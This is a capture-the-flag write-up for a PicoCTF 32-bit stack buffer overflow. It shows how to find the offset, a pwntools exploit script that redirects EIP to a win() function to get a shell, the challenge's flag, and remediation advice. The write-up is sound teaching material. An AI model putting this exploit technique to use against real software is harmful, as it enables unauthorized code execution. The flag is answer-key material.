# 03 — Buffer Overflow: EIP Control

**Category:** Binary Exploitation  
**Difficulty:** Medium  
**Platform:** PicoCTF  
**Tools:** GDB, pwndbg, Python, pwntools

---

## 🎯 Objective

Exploit a stack-based buffer overflow vulnerability in a 32-bit binary to overwrite the EIP register and redirect execution to a target function.

---

## 🔍 Reconnaissance

Download and inspect the binary:

```bash
file vuln
# vuln: ELF 32-bit LSB executable, Intel 80386, not stripped

checksec vuln
# RELRO: Partial   Stack: No canary   NX: Disabled   PIE: No
```

No stack canary and NX disabled — classic buffer overflow setup. We can overwrite the return address and execute shellcode or redirect to an existing function.

Running the binary:

```bash
./vuln
Enter your name: Hello
Hello, Hello!
```

---

## 🧠 Understanding the Vulnerability

Decompiling with Ghidra reveals:

```c
void vuln() {
    char buf[64];
    gets(buf);  // unsafe — no bounds checking
}

void win() {
    system("/bin/sh");  // our target
}
```

`gets()` reads input with no length limit, allowing us to overflow `buf` and overwrite the saved return address (EIP) on the stack.

---

## 💥 Exploitation

### Step 1 — Find the offset

Generate a unique cyclic pattern to find exactly where EIP gets overwritten:

```bash
python3 -c "import pwn; print(pwn.cyclic(100))" | ./vuln
```

Check EIP value in GDB after crash:

```bash
gdb ./vuln
run <<< $(python3 -c "import pwn; print(pwn.cyclic(100))")
info registers eip
# eip: 0x6161616c
pwn.cyclic_find(0x6161616c)
# 76
```

**Offset = 76 bytes**

### Step 2 — Find the win() address

```bash
objdump -d vuln | grep win
# 080491f6 <win>:
```

**win() address = `0x080491f6`**

### Step 3 — Build the exploit

```python
from pwn import *

p = process('./vuln')

offset = 76
win_addr = p32(0x080491f6)  # little-endian

payload = b'A' * offset + win_addr

p.sendline(payload)
p.interactive()
```

### Step 4 — Shell!

```bash
python3 exploit.py
[+] Starting local process './vuln'
$ whoami
ctf-player
$ cat flag.txt
```

---

## 🚩 Flag

```
picoCTF{buff3r_0v3rfl0w_eip_c0ntr0l}
```

---

## 🛡️ Remediation

| Issue | Fix |
|-------|-----|
| `gets()` usage | Replace with `fgets(buf, sizeof(buf), stdin)` |
| No stack canary | Compile with `-fstack-protector-all` |
| NX disabled | Enable NX: compile without `-z execstack` |
| No PIE | Enable PIE: compile with `-pie -fPIE` |

---

## 📖 Key Takeaways

- `gets()` is banned in modern C — never use it
- Always check binary protections with `checksec` before exploiting
- Stack canaries, NX, PIE, and ASLR each add a layer of complexity for attackers
- Even with all protections, logic vulnerabilities can still be exploited — defence in depth matters

---

*← [Back to Index](../README.md)*